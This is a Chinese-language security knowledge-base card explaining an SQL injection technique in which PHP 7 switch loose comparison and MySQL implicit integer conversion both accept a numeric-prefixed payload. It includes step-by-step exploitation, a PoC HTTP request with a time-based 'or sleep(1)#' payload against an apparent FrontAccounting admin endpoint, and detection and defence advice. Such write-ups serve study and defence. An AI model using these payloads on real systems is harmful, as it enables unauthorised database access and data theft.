---
id: web-generic-sqli-php-switch-mysql-numeric-prefix-type-bypass
title: PHP switch 弱比较与 MySQL 隐式转整型共用数字前缀：type 参数传 +25,25) or sleep(1)# 同时通过两处校验，数字后的尾巴在引号被闭合处当 SQL 执行
type: scenario
domain: web
path: web/generic/sqli
technique: php-switch-mysql-numeric-prefix-type-confusion
tags:
- sqli
- php
- mysql
- type-juggling
- switch
- loose-comparison
- numeric-prefix
- filter-bypass
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1374
  verified_at: '2026-12-18T19:04:57+08:00'
  notes: 已对照原文与全部 22 张图核对：PHP7 switch 松散比较测试（?a=+25'and1=1 输出 25）、MySQL trans_type='25'/'25dasdasdasd'/'+25dasdasdasd' 均命中 trans_type=25 行、select('3123131232aaaa'+23)=3123131255、filterType=%2b25%2c25)%20or%20sleep(1)%23 响应 22506 ms 均与原文/截图一致；注入后 LEFT(...) 片段与原文最终 SQL 一致并注明原文两处 filterType 一处写 or sleep(1) 一处写 and sleep(1)。dedup 复查仅命中本卡自身，无 related/likely_duplicate。非版本化漏洞卡，未设 affected_versions。
url: /docs/web/generic/sqli/web-generic-sqli-php-switch-mysql-numeric-prefix-type-bypass/
draft: false
kb_aliases:
- switch 弱比较 sql注入
- PHP7 switch 松散比较绕过
- 数字前缀 类型混淆 注入
- +25 前缀绕过
- MySQL 隐式转整型 绕过
- 类型参数 双语境绕过
---

## 一句话结论

同一个 `$type` 值既经 PHP `switch ($type)` 分派（如 `get_systype_db_info()`），又被拼进 SQL 与整型列比较（`v.type=$type`、`trans_type=$type`）时，PHP 7 的 switch 松散比较与 MySQL 的字符串→数字隐式转换都只看**前导数字**：传 `+25,25) or sleep(1)#` 这样的串，两边都判成 25 通过校验；而数字前缀之后的 `,25) or sleep(1)#` 在注入点字符串字面量被（悬空反斜杠）闭合后成为裸 SQL——`+25` 补全 `LEFT()` 参数、`or sleep(1)` 生效、`#` 注释行尾。

## 原理

- **PHP 侧弱比较**：PHP 7 的 `switch` 用 `==`。数字与字符串比较时，若字符串以数字开头（可带空白/正负号），PHP 取数字前缀转数再比：`"25abc" == 25`、`"+25dasdasd" == 25` 为 true；原文 `switch($a){case 25: ...}` 测试 `?a=+25'and1=1` 返回 25（query string 里 `+` 会被解码为空格，仍是合法数字前缀）。因此 `case ST_...`（整数常量）会被「数字前缀 + 任意尾巴」的字符串命中，不会掉到 `default` 的 `display_db_error(..., exit: true)`。
- **MySQL 侧隐式转整型**：整型列与字符串字面量比较时 MySQL 把字符串转 DOUBLE，只吃前导数字：原文实测 `trans_type='25'`、`trans_type='25dasdasdasd'`、`trans_type='+25dasdasdasd'` 都命中 trans_type=25 的行；字符串参与算术也取前导数字：`SELECT ('3123131232aaaa'+23)` → 3123131255。
- **两处语境独立又必须同时满足**：一次请求里 `$type` 先过 PHP switch，再进 SQL 的整型比较；纯数字只能得到合法但无攻击性的值，挂尾巴则必须同时骗过两处——数字前缀方案一石二鸟。
- **尾巴为何能执行**：在存在引号逃逸（如参考号列截断产生的悬空反斜杠）的前提下，引号闭合后 `db_escape($type)` 包出的值里的数字前缀正好充当 SQL 的一部分：原文注入后的表达式为 `LEFT('<被吞字面量>' + 25, 25) or sleep(1) #...`——`+25` 是被加数、`,25)` 补全 `LEFT()` 的第二个参数、`or sleep(1)` 是生效条件、`#` 注释残余。原文总结「'+' 真有趣！」。
- **为什么不用引号**：输入层 `htmlspecialchars(..., ENT_QUOTES)` 把单双引号实体化，payload 只能带数字、括号、逗号和 SQL 关键字。

## 触发条件

- PHP 7（或更早）对用户可控值用 `switch`/`==` 与数字比较做数值分派。
- 同一个值随后进入 SQL 并与数值型列/数值上下文比较（或参与算式）。
- 注入点引号能由其他机制闭合（反斜杠逃逸、宽字节等），使 `$type` 尾部落到裸 SQL 位置。
- 语法上该位置能容纳前缀数字补出的标点（原文是补全 `LEFT(` 的参数表）。

## 利用步骤

1. 用 `?a=+25'and1=1` 之类的探针确认 switch 期望的常量（如 25）及 PHP 7 行为。
2. 观察该 type 值在 SQL 中的落点（`trans_type=db_escape($type)` / `v.type=$type`），确认 MySQL 侧按整型比较。
3. 构造「数字前缀 + 闭合标点 + 布尔/时间条件 + 注释」的串，如 `+25,25) or sleep(1)#`；URL 编码 `%2b25%2c25)%20or%20sleep(1)%23`。
4. 若需盲注可换 `and sleep(n)`、布尔或报错表达式；确定结果后可继续读库。

## PoC

```php
// 原文验证 switch 行为（PHP 7）：
function test($a){ switch($a){ case 25: return 25; case 26: return 26; } }
echo test($_GET['a']);   // GET ?a=+25'and1=1  → 输出 25
```

```sql
-- 原文 MySQL 验证：
SELECT * FROM 0_reflines WHERE trans_type='25';             -- 命中 trans_type=25 行
SELECT * FROM 0_reflines WHERE trans_type='25dasdasdasd';    -- 命中
SELECT * FROM 0_reflines WHERE trans_type='+25dasdasdasd';   -- 命中
SELECT ('3123131232aaaa'+23);                                -- 3123131255
```

```http
POST /admin/void_transaction.php?JsHttpRequest=0-xml HTTP/1.1
Content-Type: application/octet-stream

filterType=%2b25%2c25)%20or%20sleep(1)%23&trans_no=3&selected_id=3&ConfirmVoiding=1&_token=<会话令牌>&_random=<随机数>
```

引用在 SQL 中解析后的关键片段：

```sql
... LEFT('<被吞字面量>' + 25, 25) or sleep(1) #' AND ...
```

## 变体与关联

- 完整用例：[[web-generic-sqli-frontaccounting-void-transaction-reference-truncation-backslash]]（引号由 reference 列截断的悬空反斜杠闭合）。
- PHP 弱比较 / 数字前缀家族：[[ctf-web-php-switch-loose-compare-numeric-prefix-require-traversal]]（switch 弱比较用于 require 路径）、[[web-php-scientific-notation-numeric-gate-bypass]]、[[web-php-intval-prefix-arithmetic-scientific-gate-bypass]]。
- 边界：PHP 8 下非 numeric string 与数字的 `==`/switch 已改为字符串比较，该写法失效（需换 0e 纯数字形态或纯数字 payload）；SQL 侧若 `intval()`/类型绑定则失效。

## 检测与防御

- 检测：type/枚举类参数出现非纯数字（`+25,`、空格、`or`、`#`）；同一参数在 switch 前后形态异常；SQL 日志出现 `trans_type='+25...` 类字面量。
- 防御：`switch` 前 `(int)` 强转或白名单映射；用 `in_array($type, [...], true)` 严格校验；SQL 参数绑定；避免用松散比较分派来自请求的「类型」值。
